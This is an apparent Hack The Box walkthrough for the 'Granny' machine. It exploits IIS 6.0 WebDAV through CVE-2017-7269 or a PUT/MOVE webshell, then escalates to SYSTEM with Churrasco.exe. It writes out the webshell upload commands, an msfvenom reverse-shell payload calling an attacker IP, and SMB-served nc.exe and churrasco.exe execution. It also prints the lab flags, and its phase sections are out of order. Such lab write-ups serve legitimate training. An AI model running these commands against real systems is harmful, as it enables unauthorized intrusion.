# ⚡ SecLabs Playbook: Granny

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Granny** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Granny` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | CVE-2017-7269 |
| **Initial Entry** | IIS 6.0 WebDAV ScStoragePathFromUrl Buffer Overflow + PUT/MOVE WebShell |
| **Escalation Path** | SeImpersonatePrivilege - Churrasco.exe (JuicyPotato) |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | IIS 6.0 WebDAV ScStoragePathFromUrl Buffer Overflow + PUT/MOVE WebShell |
| **04** | **Privilege Escalation** | SeImpersonatePrivilege - Churrasco.exe (JuicyPotato) |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

---

### Phase 1: Reconnaissance & Port Scanning

Se identifico **1 puerto TCP abierto** (puerto 80 - IIS 6.0). El servidor web es el unico servicio expuesto:

![step_01.png](./images/step_01.png)

### Phase 2: Vulnerability Analysis & Attack Surface Mapping

El script de Nmap **http-webdav-scan** identifico los metodos HTTP permitidos en el servidor, revelando que WebDAV esta habilitado:

![step_02.png](./images/step_02.png)

El servidor ejecuta el framework [**ASP.NET**](http://ASP.NET) sobre IIS 6.0:

![step_03.png](./images/step_03.png)

### Phase 3: Exploitation & Initial Foothold

El metodo HTTP **PUT** permite subir archivos al servidor a traves de WebDAV. Sin embargo, la subida directa de archivos .aspx esta bloqueada. La tecnica consiste en subir un archivo .txt con contenido ASPX y luego usar el metodo MOVE para renombrarlo a .aspx:

![step_04.png](./images/step_04.png)

Alternativamente, la maquina es vulnerable to **CVE-2017-7269**, un buffer overflow en la funcion `ScStoragePathFromUrl` de IIS 6.0 WebDAV que allows remote code execution (RCE). El modulo de Metasploit `iis_webdav_scstoragepathfromurl` explota This vulnerability:

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

### Phase 4: Local Privilege Escalation & Host Dominance

Se utilizo **local_exploit_suggester** de Metasploit para identificar rutas de escalada. La shell inicial se obtiene como `NT AUTHORITY\NETWORK SERVICE`, que tiene el privilegio **SeImpersonatePrivilege** habilitado.

### Metodo alternativo: WebShell + SMBServer + NC

Se puede explotar manualmente subiendo una webshell via PUT + MOVE:

```
curl -s -X PUT http://10.10.10.15/webshell.txt -d @webshell.aspx
curl -s -X MOVE -H "Destination:http://10.10.10.15/webshell.aspx" http://10.10.10.15/webshell.txt
```

Luego se usa `impacket-smbserver` para servir `nc.exe` y obtener reverse shell:

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

### Phase 5: Proof of Compromise & Flag Capture

#### User Proof Flag Verification

Flag del usuario Lakis: `700c5dc163014e22b3e408f8703f67d1`

![step_11.png](./images/step_11.png)

#### Root / System Proof Flag Verification

Flag del administrador: `aa4beed1c0584445ab463a6747bd06e9`

![step_12.png](./images/step_12.png)

### Phase 4: Local Privilege Escalation & Host Dominance

Con el privilegio `SeImpersonatePrivilege` habilitado, se utilizo **Churrasco.exe** (variante de JuicyPotato para Windows Server 2003) para escalar a SYSTEM:

1. Generar payload: `msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.8 LPORT=4566 -f exe -o rev.exe`
2. Servir archivos via SMB: `sudo impacket-smbserver smbFolder $(pwd)`
3. Ejecutar Churrasco: `\\10.10.14.8\smbFolder\churrasco.exe "\\10.10.14.8\smbFolder\rev.exe"`
4. Shell obtenida como `NT AUTHORITY\SYSTEM`

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **IIS 6.0 WebDAV ScStoragePathFromUrl Buffer Overflow + PUT/MOVE WebShell** | Restrict webroot write permissions, disable script execution in upload directories, and implement WAF filtering. | `powershell -Command "Get-WebConfigurationProperty -Filter 'system.webServer/handlers' -PSPath 'IIS:\Sites\Default Web Site\uploads' -Name 'accessPolicy'"` |
| **SeImpersonatePrivilege - Churrasco.exe (JuicyPotato)** | Remove impersonation privileges from service accounts using Group Policy; leverage virtual service accounts. | `whoami /priv | findstr /i 'SeImpersonatePrivilege'` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (IIS 6.0 WebDAV ScStoragePathFromUrl Buffer Overflow + PUT/MOVE WebShell) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (SeImpersonatePrivilege - Churrasco.exe (JuicyPotato)) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
